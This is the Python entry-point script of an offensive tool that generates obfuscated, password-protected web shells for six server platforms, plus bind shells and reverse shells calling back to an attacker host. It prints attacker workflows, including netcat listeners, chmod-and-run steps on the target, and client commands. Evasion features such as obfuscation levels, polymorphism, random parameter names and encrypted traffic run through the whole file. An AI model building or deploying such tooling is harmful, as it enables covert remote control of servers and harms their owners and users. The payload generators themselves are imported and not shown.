#!/usr/bin/env python3
"""
Multi-Language Web Shell Generator

Generates obfuscated, password-protected web shells for:
- PHP (Apache, Nginx, etc.)
- ASP.NET/ASPX (IIS, Windows servers)
- JSP (Tomcat, JBoss, WebLogic)
- Python (Flask, Django, WSGI)
- Node.js (Express, etc.)
- Ruby (Rails, Sinatra)

Features:
- Password protection with hashing
- Multiple obfuscation levels (0-3)
- Polymorphic generation
- Variable randomization
- Multiple shell types per language
"""

import argparse
import os
import sys

# Add generators directory to path
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

try:
    from generators import SUPPORTED_LANGUAGES, get_generator
except ImportError as e:
    print(f"Error: Could not import generators module: {e}")
    print("Make sure the generators/ directory exists with all required files.")
    sys.exit(1)


def main():
    """Generate obfuscated shells in multiple languages with encryption support."""
    parser = argparse.ArgumentParser(
        description="Multi-language web shell generator with obfuscation",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # PHP shell (default)
  %(prog)s mypassword shell.php

  # ASP.NET shell
  %(prog)s mypassword shell.aspx --language aspx

  # JSP shell with advanced obfuscation
  %(prog)s mypassword shell.jsp --language jsp --obfuscation 3

  # Python Flask shell
  %(prog)s mypassword app.py --language python --type stealth

  # Node.js Express shell
  %(prog)s mypassword server.js --language nodejs

  # Ruby Sinatra shell
  %(prog)s mypassword app.rb --language ruby

  # Generate multiple languages
  for lang in php aspx jsp python nodejs ruby; do
    %(prog)s mypass shell.$lang --language $lang
  done

Supported Languages:
  php, aspx/asp, jsp/java, python/py, nodejs/node/js, ruby/rb

Shell Types:
  basic      - Simple password-protected shell
  stealth    - Multiple exec methods, obfuscation [DEFAULT]
  advanced   - Base64 encoded I/O
  eval       - Code evaluation shell
  oneliner   - Ultra-compact single line
  polymorphic - Random type each generation
        """,
    )

    parser.add_argument("password", nargs="?", help="Password to protect the shell")
    parser.add_argument("output", nargs="?", help="Output file path")

    parser.add_argument(
        "-l",
        "--language",
        choices=list(SUPPORTED_LANGUAGES.keys()),
        default="php",
        help="Target language/platform (default: php)",
    )

    parser.add_argument(
        "-t",
        "--type",
        choices=["basic", "stealth", "advanced", "eval", "oneliner", "polymorphic", "encrypted"],
        default="stealth",
        help="Shell type (default: stealth)",
    )

    parser.add_argument(
        "-o",
        "--obfuscation",
        type=int,
        choices=[0, 1, 2, 3],
        default=2,
        help="Obfuscation level: 0=none, 1=basic, 2=medium, 3=advanced (default: 2)",
    )

    parser.add_argument(
        "--encrypt", action="store_true", help="Enable encrypted communication (AES-256-GCM)"
    )

    parser.add_argument(
        "--cipher",
        choices=["aes-gcm", "aes-cbc", "xor"],
        default="aes-gcm",
        help="Encryption cipher for encrypted shells (default: aes-gcm)",
    )

    parser.add_argument(
        "--param-pass", default=None, help="Custom parameter name for password (default: random)"
    )

    parser.add_argument(
        "--param-cmd", default=None, help="Custom parameter name for command (default: random)"
    )

    parser.add_argument(
        "--mode",
        choices=["web", "bind", "reverse"],
        default="web",
        help="Shell mode to generate: web (HTTP), bind (target listens), reverse (target connects back)",
    )

    # Alias flags for mode selection
    parser.add_argument(
        "--web",
        action="store_const",
        const="web",
        dest="mode_flag",
        help="Generate web shell (same as --mode web)",
    )

    parser.add_argument(
        "--bind",
        action="store_const",
        const="bind",
        dest="mode_flag",
        help="Generate bind shell (same as --mode bind)",
    )

    parser.add_argument(
        "--reverse",
        action="store_const",
        const="reverse",
        dest="mode_flag",
        help="Generate reverse shell (same as --mode reverse)",
    )

    parser.add_argument(
        "--target",
        default=None,
        help="For reverse shells: the attacker IP or hostname to embed as default (optional)",
    )

    parser.add_argument(
        "--port",
        type=int,
        default=None,
        help="Default port to embed into bind/reverse shells (optional)",
    )

    parser.add_argument(
        "--show-languages", action="store_true", help="Show all supported languages and exit"
    )

    args = parser.parse_args()

    # Apply mode flag aliases if specified
    if args.mode_flag:
        args.mode = args.mode_flag

    # Show languages if requested
    if args.show_languages:
        print("Supported Languages:")
        print("=" * 60)
        langs_shown = set()
        for _lang_alias, gen_class in SUPPORTED_LANGUAGES.items():
            class_name = gen_class.__name__
            if class_name not in langs_shown:
                langs_shown.add(class_name)
                temp_gen = gen_class("test", 0)
                ext = temp_gen.get_file_extension()
                name = temp_gen.get_language_name()
                aliases = [k for k, v in SUPPORTED_LANGUAGES.items() if v == gen_class]
                print(f"  {name:<20} {ext:<10} Aliases: {', '.join(aliases)}")
        sys.exit(0)

    # Check required args if not showing languages
    if not args.show_languages:
        if not args.password or not args.output:
            parser.error("password and output are required when not using --show-languages")

    try:
        # Create generator
        generator = get_generator(args.language, args.password, args.obfuscation)

        # Enable encryption if requested
        if args.encrypt or args.type == "encrypted":
            if hasattr(generator, "enable_encryption"):
                generator.enable_encryption(args.cipher)

        # Override parameter names if specified
        if args.param_pass:
            generator.var_names["pass"] = args.param_pass
        if args.param_cmd:
            generator.var_names["cmd"] = args.param_cmd

        # Generate shell depending on selected mode
        shell_code = ""
        if args.mode == "web":
            if args.type == "basic":
                shell_code = generator.generate_basic_shell()
            elif args.type == "stealth":
                shell_code = generator.generate_stealth_shell()
            elif args.type == "advanced":
                shell_code = generator.generate_advanced_shell()
            elif args.type == "eval":
                shell_code = generator.generate_eval_shell()
            elif args.type == "oneliner":
                shell_code = generator.generate_oneliner()
            elif args.type == "polymorphic":
                shell_code = generator.generate_polymorphic_shell()
            elif args.type == "encrypted":
                if hasattr(generator, "generate_encrypted_shell"):
                    shell_code = generator.generate_encrypted_shell()
                else:
                    raise ValueError(
                        f"Generator for {args.language} does not support encrypted shells"
                    )
            else:
                shell_code = generator.generate_stealth_shell()

        elif args.mode == "bind":
            # Bind shells: target listens, attacker connects
            if hasattr(generator, "generate_bind_shell"):
                # pass port if provided
                if args.port:
                    shell_code = generator.generate_bind_shell(port=args.port)
                else:
                    shell_code = generator.generate_bind_shell()
            else:
                raise ValueError(f"Generator for {args.language} does not support bind shells")

        elif args.mode == "reverse":
            # Reverse shells: target connects back to attacker
            if hasattr(generator, "generate_reverse_shell"):
                tgt = args.target if args.target else "ATTACKER_IP"
                prt = args.port if args.port else 4444
                shell_code = generator.generate_reverse_shell(target=tgt, port=prt)
            else:
                raise ValueError(f"Generator for {args.language} does not support reverse shells")

        # Write to file
        with open(args.output, "w", encoding="utf-8") as f:
            f.write(shell_code)

        # Get connection info (if available)
        conn_info = (
            generator.get_connection_info() if hasattr(generator, "get_connection_info") else {}
        )

        # Print information based on selected mode
        if args.mode == "web":
            lang_name = conn_info.get("language", args.language)
            print(f"[+] Generated {args.type} {lang_name} shell")
            print(f"[+] Password: '{args.password}'")
            print(f"[+] Output: {args.output} ({len(shell_code)} bytes)")
            print(f"[+] Obfuscation level: {args.obfuscation}")

            if args.type not in ["oneliner"]:
                print(f"[+] Password parameter: {conn_info.get('password_param', '<param>')}")
                print(f"[+] Command parameter: {conn_info.get('command_param', '<param>')}")

            print(f"\n[+] Usage:")
            if args.type == "encrypted":
                print("    # Commands are automatically encrypted (AES-256-GCM)")
                print(
                    f"    valak.py http://target/{args.output} --encrypt "
                    f"--password {args.password} --param {conn_info.get('command_param', '<param>')}"
                )
                print(f"    # Cipher: {args.cipher}")
            elif args.type == "advanced":
                print("    # Commands must be base64 encoded")
                print(
                    f"    valak.py http://target/{args.output} "
                    f"--param {conn_info.get('command_param', '<param>')} --encoding base64"
                )
            else:
                print(
                    f"    valak.py http://target/{args.output} "
                    f"--param {conn_info.get('command_param', '<param>')}"
                )

        elif args.mode == "bind":
            lang_name = conn_info.get("language", args.language)
            print(f"[+] Generated bind {lang_name} shell")
            print(f"[+] Password: '{args.password}'")
            print(f"[+] Output: {args.output} ({len(shell_code)} bytes)")

            # Usage examples for bind shells
            print(f"\n[+] Run on target (example):")
            # Many bind shells expect: ./script <password> <port>
            print(f"    chmod +x {args.output}")
            default_port = args.port if args.port else "<port>"
            print(f"    ./{args.output} {args.password} {default_port}")

            print("\n[+] Connect from attacker:")
            print("    # Use shellconnect.py (recommended)")
            print(
                f"    shellconnect.py --bind <target>:{default_port} " f"--password {args.password}"
            )
            print(f"    # Or netcat: nc <target> {default_port}")

        elif args.mode == "reverse":
            lang_name = conn_info.get("language", args.language)
            print(f"[+] Generated reverse {lang_name} shell")
            print(f"[+] Password: '{args.password}'")
            print(f"[+] Output: {args.output} ({len(shell_code)} bytes)")

            # Provide connection workflow for reverse shells
            default_port = args.port if args.port else 4444
            tgt = args.target if args.target else "ATTACKER_IP"

            print("\n[+] Start listener on attacker:")
            print(
                f"    shellconnect.py --listen 0.0.0.0:{default_port} "
                f"--password {args.password}"
            )
            print(f"    # Or with netcat: nc -lvnp {default_port}")

            print("\n[+] Run on target (example):")
            print(f"    chmod +x {args.output}")
            print(f"    ./{args.output} {args.password} {tgt} {default_port}")

    except ValueError as e:
        print(f"[!] Error: {e}")
        sys.exit(1)
    except Exception as e:
        print(f"[!] Unexpected error: {e}")
        import traceback

        traceback.print_exc()
        sys.exit(1)


if __name__ == "__main__":
    main()
